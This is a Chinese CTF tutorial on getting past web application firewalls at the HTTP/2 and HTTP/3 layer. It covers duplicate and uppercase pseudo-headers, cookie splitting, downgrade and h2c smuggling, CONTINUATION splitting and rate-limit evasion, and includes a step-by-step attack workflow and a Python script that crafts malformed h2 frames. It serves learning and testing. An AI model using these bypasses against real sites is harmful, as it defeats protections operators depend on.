---
title: "CTF Web - HTTP/2 与 HTTP/3 层 WAF 绕过"
categories: ["web"]
topics:
  - "HTTP/2 伪头顺序与重复伪头"
  - "HPACK 与 cookie 字段拆分"
  - "h2 到 h1.1 降级转换点"
  - "CONTINUATION 分帧与头部块"
  - "HTTP/3 与 QUIC 的检查覆盖"
  - "Akamai h2 指纹与限速面"
signals:
  - "curl -I --http2 返回 HTTP/2 200"
  - "openssl s_client 协商 ALPN 为 h2"
  - "响应头 Alt-Svc 含 h3=\":443\""
  - "h2 请求返回空 body 的 400 且带 RST_STREAM"
  - "重复 :path 伪头请求返回 200 而非拒"
  - "访问日志中 server_protocol 为 HTTP/2.0"
  - "Upgrade: h2c 请求返回 101 Switching Protocols"
load_when: "目标支持 HTTP/2 或 HTTP/3、HTTP/1.1 载荷被拦而怀疑帧层未被检查，或需要解释 h2 请求为何在源站变成另一条 URL 时加载"
---

# CTF Web - HTTP/2 与 HTTP/3 层 WAF 绕过

> **适用版本**：Nginx 1.25.1+（`http2 on;` 合并指令）、Envoy 1.24–1.32、Apache httpd 2.4.17–2.4.58（CONTINUATION flood 影响窗口）、Node 18/20/22、Cloudflare/Fastly/Akamai 边缘（2025–2026 线上）、curl 8.x、nghttp2 1.58+。
> **最后更新**：2026-12-13
> **覆盖**：HTTP/2 帧与伪头语义、HPACK 编码差异、h2→h1.1 降级点、CONTINUATION 分帧、HTTP/3/QUIC 的检查落差、h2 指纹与限速；不覆盖 TLS 层指纹（另见 JA3/JA4 一篇）。
> **参考**：RFC 9113、RFC 9114、RFC 7541、RFC 9000、PortSwigger HTTP/2 研究、Bishop Fox H2C Smuggling

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

h2/h3 绕过的前提是「帧层被检查、语义层被转换」，而多数 WAF 只在转换后的 h1 语义上做匹配。先确认协议栈，再确认哪一层被检查。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| `curl -sI --http2 https://target/` 首行是 `HTTP/2 200` | 端到端支持 h2 | 用帧级工具复测同一路径 |
| `openssl s_client -alpn h2` 输出 `ALPN protocol: h2` | TLS 层协商成功 | 排除中间设备强制 h1 |
| 响应头 `Alt-Svc: h3=":443"; ma=86400` | 支持 HTTP/3（UDP 443） | 用 `curl --http3-only` 对比结果 |
| `Upgrade: h2c` 返回 `101 Switching Protocols` | 明文 h2 升级被代理转发 | 试 h2c smuggling |
| h2 请求返回空 body 的 400 | 帧层协议错误（PROTOCOL_ERROR） | 用 `nghttp -nv` 看 RST_STREAM 错误码 |
| 重复 `:path` 返回 200 | 该实现 lenient，last-wins 或 first-wins | 用它制造两层的 URL 分歧 |
| 大写头名（`X-Foo`）被接受 | 实现未按 RFC 9113 校验 | 用它绕过按小写匹配的规则 |
| `TE: trailers` 通过、`TE: chunked` 被拒 | 符合 RFC 的实现 | 正常，转其他变体 |
| `421 Misdirected Request` | 连接合并（coalescing）被拒 | 换 SNI 或独立连接 |
| 日志 `server_protocol` 为 `HTTP/2.0`、`http2` 为 `h2` | Nginx 侧确认走 h2 | 对比 CDN 日志的 `ClientRequestProtocol` |
| `curl --http3-only` 成功而 h2 被拦 | h3 路径检查覆盖不足 | 优先走 h3，注意 UDP 可达性 |
| 同一 URL 在 h2 与 h1.1 下响应不同 | 转换点存在解析差异 | 差分定位是哪一跳改写了请求 |

一个前置判断：如果边缘把 h2 直接终止并回源 h1.1，那么所有「h2 特性」只在边缘到客户端这一段有效，能否利用取决于**转换器**如何把伪头映射成请求行。这是本类问题的核心，而不是「h2 支持不支持」。

## 核心知识点

### 1. 帧结构与伪头语义

HTTP/2 的每个帧有 9 字节头：24 位长度、8 位类型、8 位标志、31 位流 ID。类型 0x0 DATA、0x1 HEADERS、0x2 PRIORITY、0x3 RST_STREAM、0x4 SETTINGS、0x5 PUSH_PROMISE、0x6 PING、0x7 GOAWAY、0x8 WINDOW_UPDATE、0x9 CONTINUATION。

请求伪头固定四个：`:method`、`:scheme`、`:path`、`:authority`（CONNECT 时省略 `:scheme` 与 `:path`）。RFC 9113 的硬性约束给了三个可利用点：

- 伪头必须出现在普通头之前，且**每个只能出现一次**；重复即 malformed。但部分实现按「最后一个生效」处理，不返回 RST_STREAM。
- 头名必须全小写，出现大写即 malformed；按大小写匹配的规则会漏掉这种「本该被拒却通过」的请求。
- 连接相关头（`Connection`、`Keep-Alive`、`Proxy-Connection`、`Transfer-Encoding`、`Upgrade`）禁止出现；`TE` 只允许值 `trailers`。

版本窗口：RFC 9113 于 2022 年取代 RFC 7540，但大量边缘仍按 7540 实现，宽容度更高。判断方法就是发一个重复 `:path`，看是 RST_STREAM 还是 200。

### 2. HPACK 与 cookie 拆分

HPACK（RFC 7541）用静态表（61 项）+ 动态表 + Huffman 编码压缩头块。对绕过的意义不在压缩，而在**同一语义可以有多种合法编码**：

- 同一个字符串可以索引表示、字面量表示、Huffman 编码或原文，解压后完全一致。任何按字节比对的检查都会失真。
- 头字段可以拆成多个同名字段。RFC 9113 明确允许 `cookie` 拆成多个字段，接收方用 `; ` 拼接还原。于是边缘看到 3 个 cookie 头，源站看到 1 个完整 cookie——把载荷放在最后一个分片即可。
- 动态表是有状态的，同一连接上第 N 个请求的头块可能只发一个索引号。这让「逐请求检查」的中间件必须维护解码状态，实现偷懒就会看到空头。

检测侧：`tshark -Y 'http2.headers'` 能看到解码后的字段；若抓包显示 3 个 cookie 字段而应用日志只有 1 个，差异即成立。

### 3. h2 到 h1.1 的降级转换点

边缘终止 h2、回源 h1.1 时，转换器要做四件事：把 `:method`+`:path`+`:scheme` 拼成请求行、把 `:authority` 写进 `Host`、把普通头小写还原（或保持小写）、按需补 `Content-Length`。

历史与现状：

- 早年多次出现「h2 伪头里塞 CRLF 导致回源请求行注入」，现代实现（Envoy、Nginx、主流 CDN）已做字符白名单，基本失效，未在 2025 后的版本上复现，报告中应标注「已修补」。
- 仍然存在的是**长度与时序**问题：`content-length` 头与 DATA 帧实际长度不一致时，有的转换器按头写 CL、有的按实际长度写，回源端据此截断，形成 h2 版的 CL 走私面。
- `:authority` 与 `Host` 同时出现且不一致时，转换器选哪个决定了源站的虚拟主机路由，也决定了 WAF 的规则作用在哪个 host 上。

验证方法：同一路径分别用 h2 与 h1.1 请求，比较 `curl -w '%{size_download}'` 与源站日志里的 `$request`，不一致就说明转换器在改写。

### 4. CONTINUATION 与头部块分帧

HEADERS 帧的 `END_HEADERS` 标志未置位时，头块由后续 CONTINUATION 帧续传，中间不允许插入其他类型的帧。这带来两个面：

- **检查截断**：只解析第一帧的中间件会把被拆开的头块当成不完整，从而跳过检查；源站拼接后得到完整头。
- **资源耗尽**：无限 CONTINUATION 可打满内存，即 2024 年的 CONTINUATION flood。CVE-2024-27316 影响 Apache httpd 2.4.17–2.4.58，CVE-2024-27983 影响 Node.js 的 http2 实现；两者都是 DoS 而非绕过，但在 CTF 里常与「超长 header 导致 WAF 放弃检查」一起考。

检测侧：`tshark -Y 'http2.type == 0x9'` 统计 CONTINUATION 数量；服务端日志出现 `http2: excessive CONTINUATION frames` 一类文本即命中。

### 5. HTTP/3 与 QUIC 的覆盖落差

HTTP/3 跑在 QUIC（RFC 9000）之上，UDP 443，TLS 1.3 内建，头部压缩换成 QPACK（RFC 9204）。对 WAF 的影响是结构性的：

- 多数边缘把 h3 终止后与 h2 走同一套规则，但**帧级检查往往缺失**，因为工具链与日志字段都还以 h1/h2 为主。
- 发现方式：响应头 `Alt-Svc: h3=":443"`；也可直接 `curl --http3-only` 试。
- 常见落差：某些网络只封 TCP 而不封 UDP，导致 h2 被拦、h3 可达；反向也有。
- QPACK 的动态表与 h2 类似，但阻塞式解码不同，中间件更容易「解不出来就放行」。

检测侧：Cloudflare Logpush 的 `ClientRequestProtocol` 会区分 `HTTP/2` 与 `HTTP/3`；源站 Nginx 需要开启 `listen 443 quic` 才有 h3 日志，未开启时 h3 流量在边缘就终止了。

### 6. h2 指纹与限速面

服务端可以从客户端的第一批帧推出指纹：SETTINGS 参数的**顺序与取值**、WINDOW_UPDATE 的增量、PRIORITY 帧内容、伪头顺序。Akamai 的格式大致是 `SETTINGS|WINDOW_UPDATE|PRIORITY|伪头顺序`，例如 `1:65536;2:0;4:6291456;6:262144|15663105|0|m,a,s,p`。

- SETTINGS 参数 ID：0x1 HEADER_TABLE_SIZE、0x2 ENABLE_PUSH、0x3 MAX_CONCURRENT_STREAMS、0x4 INITIAL_WINDOW_SIZE、0x5 MAX_FRAME_SIZE、0x6 MAX_HEADER_LIST_SIZE。
- 顺序本身是指纹的一部分：真实 Chrome 与 Go 客户端发出的顺序不同，改一个参数就可能从「浏览器」掉到「脚本」。
- 限速绕过：开多条流并发（受 MAX_CONCURRENT_STREAMS 限制，Nginx 默认 128）、用 PRIORITY 影响调度、或利用 h2 的连接复用把多个虚拟主机合到一条连接（coalescing），让按连接计数的限速失真。
- Rapid Reset（CVE-2023-44487）：快速发 HEADERS 再 RST_STREAM，服务端反复建流，属于资源面而非绕过面，但常被用来压垮限速实现。

检测侧：Envoy 的 `http2.*` 统计、Nginx 的 `$http2` 变量、以及 RST_STREAM 错误码（0x1 PROTOCOL_ERROR、0x7 REFUSED_STREAM、0xb ENHANCE_YOUR_CALM）都是可观测证据。

## 攻击链与解题流程

### Step 1 确认协议栈

**目的**：区分「支持 h2」与「端到端 h2」，以及是否存在 h3 入口。

**命令**：

```bash
# TLS 层看 ALPN 协商结果
openssl s_client -connect target.example:443 -servername target.example -alpn h2 -brief </dev/null 2>&1 | head -12

# 应用层发一次 h2 请求
curl -sS -I --http2 https://target.example/ | head -5

# 试 h3（需要 curl 带 HTTP/3 支持）
curl -sS -I --http3-only https://target.example/ 2>&1 | head -8
```

**失败分支**：`ALPN protocol: http/1.1` 说明中间设备降级，h2 面关闭；`curl: (1) Unsupported protocol` 说明本机 curl 无 h3 支持，换 `--http2` 或装带 quiche 的构建；`HTTP/3 200` 但业务 403，说明规则在转换后仍生效，转 Step 3。

### Step 2 抓帧建立基线

**目的**：拿到客户端实际发出的伪头顺序、SETTINGS、以及服务端的 RST_STREAM 行为。

**命令**：

```bash
# -n 不解码域名，-v 打印帧，-H 追加头
nghttp -nv https://target.example/ 2>&1 | sed -n '1,80p'

# 抓包侧核对帧序列
tshark -i any -f 'tcp port 443' -Y 'http2' -T fields \
  -e http2.type -e http2.flags -e http2.headers.path 2>/dev/null | head -40
```

**失败分支**：`nghttp: SSL/TLS handshake failure` 说明 ALPN 被拒，回到 Step 1；抓到 `http2.type` 为空说明解密失败，需 `SSLKEYLOGFILE` 配合；服务端只回 SETTINGS 与 GOAWAY，说明它拒绝该客户端指纹，换客户端实现。

### Step 3 试探伪头与头名宽容度

**目的**：找出「本该 malformed 却被接受」的实现，这是最有价值的分歧点。

**命令**：

```bash
# 用 h2 脚本发重复 :path / 大写头名，见「工具与脚本模板」
python3 h2_dup_path.py target.example 443 /safe /admin

# 同时用 h1.1 发同一语义作为对照
curl -sS -o /dev/null -w '%{http_code}\n' https://target.example/safe
```

**失败分支**：脚本收到 `RST_STREAM code=1 (PROTOCOL_ERROR)` 说明实现严格，该面关闭；收到 `GOAWAY` 说明连接被判违规；收到 200 但 body 与 `/safe` 相同，说明服务端取了第一个 `:path`（first-wins），把恶意路径放前面即可。

### Step 4 降级差异验证

**目的**：确认 h2 与 h1.1 在源站被解释成不同请求，而不是同一请求。

**命令**：

```bash
# 同一语义两种协议，比较响应长度与状态
for proto in --http1.1 --http2; do
  echo "== $proto"
  curl -sS $proto -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' \
    'https://target.example/api?x=1'
done

# 带 content-length 伪头与较短 DATA，观察是否被截断（见脚本参数）
```

**失败分支**：两者响应逐字节相同，说明转换器严格按语义重建，该面关闭；h2 返回 400 而 h1.1 返回 200，说明转换器对某个伪头做了额外校验，逐个去掉再试。

### Step 5 放大并留证

**目的**：把差异变成可复现的利用链，并保存帧级证据。

**命令**：

```bash
# 保存一次完整帧交互作为证据
SSLKEYLOGFILE=/tmp/keys.log nghttp -nv https://target.example/ > /tmp/h2.trace 2>&1
tshark -r /tmp/h2.pcap -o tls.keylog_file:/tmp/keys.log -Y 'http2.headers' \
  -T fields -e http2.headers.path -e http2.headers.authority 2>/dev/null | head

# 并发压测限速面（谨慎，仅授权范围）
h2load -n 200 -c 10 -m 5 https://target.example/ 2>&1 | tail -12
```

**失败分支**：`h2load` 大量 `status=0` 说明被 RST_STREAM 拒绝，降并发；限速始终不触发说明计数在连接层，改多连接；抓包无解密内容说明服务端未用可导出密钥的套件，改用 `nghttp -v` 的应用层日志作为证据。

## 常见变体与绕过

1. **重复 `:path`** → 适用：边缘取第一个、源站取最后一个（或反之） → 与主线差异是请求行由哪一份拼出，规则匹配的路径与实际执行的路径可以不同。
2. **重复 `:authority`** → 适用：多虚拟主机共用一个边缘 → 差异是规则按 host A 匹配、源站按 host B 路由。
3. **大写头名** → 适用：实现未按 RFC 9113 拒绝 malformed → 差异是按小写字面匹配的规则直接漏掉该头。
4. **`content-length` 伪头与 DATA 长度不符** → 适用：转换器按头写 CL → 差异是源站只读到前 N 字节，剩余字节可能被当作下一请求。
5. **cookie 拆成多个字段** → 适用：边缘逐字段检查、源站拼接 → 差异是载荷落在最后一个分片。
6. **CONTINUATION 分帧** → 适用：边缘只解析首帧 → 差异是头块被切成两段后规则看不到完整值。
7. **超大 header list（超过 MAX_HEADER_LIST_SIZE）** → 适用：服务端截断而非拒绝 → 差异是被截断的尾部不受检查。
8. **h2c 升级走私** → 适用：代理无条件转发 `Upgrade: h2c` → 差异是升级后的帧不再经过 h1 规则。
9. **h2→h1 降级走私** → 适用：边缘终止 h2 回源 h1.1 且转换不严格 → 差异是注入点在伪头里而非 h1 头里。
10. **HTTP/3 直连** → 适用：只封 TCP、UDP 443 可达 → 差异是完全绕开 h1/h2 的检查链。
11. **PRIORITY 帧扰动** → 适用：限速按流加权 → 差异是低优先级流被延后，实际吞吐不受限。
12. **连接合并（coalescing）** → 适用：同证书多域名 → 差异是按域名计的规则与按连接计的限速发生错配，被拒时表现为 `421`。

## 工具与脚本模板

- **curl**：`--http2`、`--http3-only`、`--tls-max`、`-w '%{http_version}'` 一次确认协议版本；`--raw` 关闭解码便于观察。
- **nghttp**（nghttp2 套件）：`-nv` 打印完整帧序列，`-H` 加头，`--no-dep` 去掉依赖树；排查伪头顺序的首选。
- **h2load**：`-n` 总请求、`-c` 连接数、`-m` 每连接并发流，用来测限速与并发上限。
- **h2spec**：`h2spec -h target -p 443 -t -k` 跑一致性用例，能直接告出目标实现宽容了哪些 malformed 请求。
- **h2csmuggler**（Assetnote）：检测 `Upgrade: h2c` 是否被代理转发，输出 `VULNERABLE` 或 `NOT VULNERABLE`。
- **Burp Suite**：Repeater 自 2021.9 起原生支持 h2，可在 Inspector 里改伪头；注意它默认会规范化部分头。
- **mitmproxy**：`--mode upstream:` 下可观察 h2 解码后的头，适合验证 cookie 拆分。
- **tshark/Wireshark**：`-Y 'http2.headers'`、`-Y 'http2.type == 0x9'`，配合 `SSLKEYLOGFILE` 解密。
- **python-h2 / hyperframe / hpack**：直接构造帧，是唯一能精确控制伪头重复与分帧的方式。
- **aioquic**：Python 的 QUIC/HTTP3 客户端，可绕过 TCP 侧限制直连 UDP 443。
- **quiche**（Cloudflare）：`quiche-client --http3-only`，与 curl 的 h3 实现互为对照。
- **openssl s_client**：`-alpn h2` 确认协商，`-msg` 看 ClientHello 里的 ALPN 列表。
- **自定义帧脚本**（下附）：发送重复伪头与分帧头块，打印服务端响应帧类型。

```python
#!/usr/bin/env python3
# 用法: python3 h2_dup_path.py HOST PORT PATH1 PATH2 [split]
# 依赖: pip install hpack hyperframe
# 说明: 手工拼 HTTP/2 帧，向同一流发送两个 :path 伪头，观察服务端取哪个；
#       第 5 个参数为 split 时把同一头块拆成 HEADERS + CONTINUATION 两帧。
#       输出为响应帧摘要，无文件写入。
import socket, ssl, sys
from hpack import Encoder
from hyperframe.frame import HeadersFrame, ContinuationFrame, SettingsFrame

HOST, PORT = sys.argv[1], int(sys.argv[2])
P1, P2 = sys.argv[3], sys.argv[4]
PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"

ctx = ssl.create_default_context()
ctx.set_alpn_protocols(["h2"])
raw = socket.create_connection((HOST, PORT), timeout=10)
sock = ctx.wrap_socket(raw, server_hostname=HOST)
if sock.selected_alpn_protocol() != "h2":
    sys.exit("ALPN 未协商到 h2，目标可能被降级")

sock.sendall(PREFACE)
settings = SettingsFrame(0)
settings.settings = [(0x3, 100)]          # MAX_CONCURRENT_STREAMS
sock.sendall(settings.serialize())

enc = Encoder()
# 关键：同一流里放两个 :path，RFC 9113 视为 malformed，但实现未必拒绝
block = enc.encode([
    (":method", "GET"),
    (":scheme", "https"),
    (":authority", HOST),
    (":path", P1),
    (":path", P2),                        # 重复伪头
    ("user-agent", "curl/8.5.0"),
])

f = HeadersFrame(1)
if len(sys.argv) > 5 and sys.argv[5] == "split":
    # 头块按字节从中切开：HPACK 片段允许跨帧边界，中间件若只看首帧就漏掉后半段
    half = len(block) // 2
    f.data = block[:half]
    f.flags.add("END_STREAM")
    sock.sendall(f.serialize())
    c = ContinuationFrame(1)
    c.data = block[half:]
    c.flags.add("END_HEADERS")
    sock.sendall(c.serialize())
else:
    # 单帧发送：END_HEADERS 与 END_STREAM 同置于 HEADERS
    f.data = block
    f.flags.add("END_HEADERS")
    f.flags.add("END_STREAM")
    sock.sendall(f.serialize())

buf = b""
try:
    while True:
        chunk = sock.recv(65535)
        if not chunk:
            break
        buf += chunk
        if len(buf) > 65535:
            break
except socket.timeout:
    pass

# 解析响应帧类型，重点看 RST_STREAM(0x3) / GOAWAY(0x7) / HEADERS(0x1)
i, found = 0, []
while i + 9 <= len(buf):
    length = int.from_bytes(buf[i:i+3], "big")
    ftype = buf[i+3]
    flags = buf[i+4]
    sid = int.from_bytes(buf[i+5:i+9], "big") & 0x7FFFFFFF
    if ftype == 0x3:
        code = int.from_bytes(buf[i+9:i+13], "big")
        found.append(f"RST_STREAM stream={sid} code={code}")
        if code == 1:
            print("=> 实现严格，重复伪头被判 PROTOCOL_ERROR")
    elif ftype == 0x1:
        found.append(f"HEADERS stream={sid} flags=0x{flags:02x}")
    elif ftype == 0x7:
        found.append(f"GOAWAY last_stream={sid}")
    i += 9 + length

print("frames:", found or "no response frames")
print("提示: 若返回 HEADERS 且应用行为跟随后一个路径，则 first-wins/last-wins 已确认为可利用")
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 把「支持 h2」当成「端到端 h2」 | 本地 h2 成功，边缘仍按 h1 处理 | `curl -w '%{http_version}'` 与源站 `$server_protocol` 对照 |
| 用 curl 发重复伪头 | curl 自动去重，永远发不出去 | 必须用 h2 库或 hyperframe 手拼帧 |
| 忽略 ALPN 被中间设备改写 | 明明配置 h2 却协商到 h1.1 | `openssl s_client -alpn h2` 看实际结果 |
| 认为 CONTINUATION 一定被拒绝 | 严格实现直接 RST_STREAM | 用 `tshark -Y 'http2.type == 0x9'` 看是否真发出去 |
| h3 测试时本机无 QUIC 支持 | `curl: (1) Unsupported protocol` | `curl -V` 查看是否有 HTTP3 特性 |
| 忘记 h2 头名必须小写 | 脚本报 `invalid header name` | 编码前统一 `.lower()` |
| 把 RST_STREAM 当成服务器崩溃 | 实际是协议层拒绝 | 读错误码，0x1 是 PROTOCOL_ERROR |
| 忽略 421 | 以为是 WAF 拦截 | 看 `Alt-Svc` 与证书 SAN，判断是否连接合并 |

## 进阶方向

1. **转换器实现对照**：读 Envoy 的 `codec_impl` 与 Nginx 的 `ngx_http_v2_module`，把「伪头到请求行」的映射逐条列出来，形成判断表。
2. **h3 工具链**：用 aioquic 或 quiche 写自己的 h3 客户端，才能控制 QPACK 与帧时序，公开工具大多还不支持帧级操作。
3. **指纹对抗**：把 SETTINGS 顺序、WINDOW_UPDATE 增量、伪头顺序做成可配置模板，对照 Akamai 指纹格式验证，再与 JA3/JA4 组合成完整客户端画像。
4. **DoS 与限速的边界**：Rapid Reset、CONTINUATION flood 属于资源面，理解它们的目的是判断「限速规则是否可被 h2 特性旁路」，而不是真的去打。
5. **标准演进**：跟踪 RFC 9113 的勘误与 h2 扩展草案，规范每修一处，实现的分歧面就移动一次。

## 参考来源

- [RFC 9113: HTTP/2](https://www.rfc-editor.org/rfc/rfc9113.html) （访问于 2026-12-13）
- [RFC 9114: HTTP/3](https://www.rfc-editor.org/rfc/rfc9114.html) （访问于 2026-12-13）
- [RFC 7541: HPACK Header Compression for HTTP/2](https://www.rfc-editor.org/rfc/rfc7541.html) （访问于 2026-12-13）
- [RFC 9000: QUIC: A UDP-Based Multiplexed and Secure Transport](https://www.rfc-editor.org/rfc/rfc9000.html) （访问于 2026-12-13）
- [PortSwigger Research: HTTP/2（The Sequel is Always Worse）](https://portswigger.net/research/http2) （访问于 2026-12-13）
- [Bishop Fox: H2C Smuggling in the Wild](https://bishopfox.com/blog/h2c-smuggling-request) （访问于 2026-12-13）
- [Apache HTTP Server 2.4 安全公告（含 CVE-2024-27316）](https://httpd.apache.org/security/vulnerabilities_24.html) （访问于 2026-12-13）
- [nghttp2 项目主页](https://github.com/nghttp2/nghttp2) （访问于 2026-12-13）
- [python-hyper/h2 文档与源码](https://github.com/python-hyper/h2) （访问于 2026-12-13）
